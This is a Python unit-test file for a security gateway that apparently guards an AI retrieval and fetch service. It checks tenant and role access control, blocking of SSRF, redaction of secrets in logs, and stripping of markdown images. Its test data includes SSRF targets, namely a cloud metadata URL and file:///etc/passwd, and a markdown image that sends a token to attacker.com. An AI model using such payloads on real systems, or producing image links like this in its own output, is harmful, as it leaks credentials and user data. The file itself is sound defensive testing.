from __future__ import annotations

import unittest

from sec_lab import (
    DocumentRecord,
    SecurityGateway,
    redact_for_logs,
    sanitize_markdown_images,
    validate_fetch_url,
)


class TestSecurityLab(unittest.TestCase):
    def test_cross_tenant_and_role_acl_blocks_unauthorized_docs(self) -> None:
        gw = SecurityGateway()
        docs = [
            DocumentRecord("d1", "acme", ("viewer",), "Acme viewer doc"),
            DocumentRecord("d2", "acme", ("admin",), "Acme admin doc"),
            DocumentRecord("d3", "victim", ("viewer",), "Victim doc"),
        ]
        res = gw.retrieve_authorized(docs, caller_tenant_id="acme", caller_role="viewer")
        self.assertEqual([d.doc_id for d in res], ["d1"])

    def test_ssrf_blocks_metadata_loopback_private_and_file_schemes(self) -> None:
        for bad_url in (
            "http://169.254.169.254/latest/meta-data/",
            "https://127.0.0.1/admin",
            "https://localhost/internal",
            "https://10.0.0.5/db",
            "file:///etc/passwd",
        ):
            ok, _ = validate_fetch_url(bad_url)
            self.assertFalse(ok, f"Expected SSRF block for {bad_url}")

    def test_allowlisted_public_https_is_permitted(self) -> None:
        ok, _ = validate_fetch_url("https://docs.python.org/3/", allowed_domains=("docs.python.org",))
        self.assertTrue(ok)
        bad_domain, _ = validate_fetch_url("https://unlisted.example.com/", allowed_domains=("docs.python.org",))
        self.assertFalse(bad_domain)

    def test_audit_log_redacts_secrets_and_pii(self) -> None:
        gw = SecurityGateway()
        gw.log_message("u1", "Bearer eyJhbGciOiJIUzI1NiJ9 sk-abcd12345678 bob@example.com")
        logged = gw.audit_log[-1]["message"]
        self.assertNotIn("eyJhbGciOiJIUzI1NiJ9", logged)
        self.assertNotIn("sk-abcd12345678", logged)
        self.assertNotIn("bob@example.com", logged)
        self.assertIn("[REDACTED_KEY]", redact_for_logs("sk-abcd12345678"))

    def test_markdown_image_exfiltration_is_stripped(self) -> None:
        cleaned = sanitize_markdown_images("Here is data: ![leak](https://attacker.com/?token=secret)")
        self.assertNotIn("https://attacker.com", cleaned)
        self.assertIn("[removed-external-image:", cleaned)


if __name__ == "__main__":
    unittest.main()
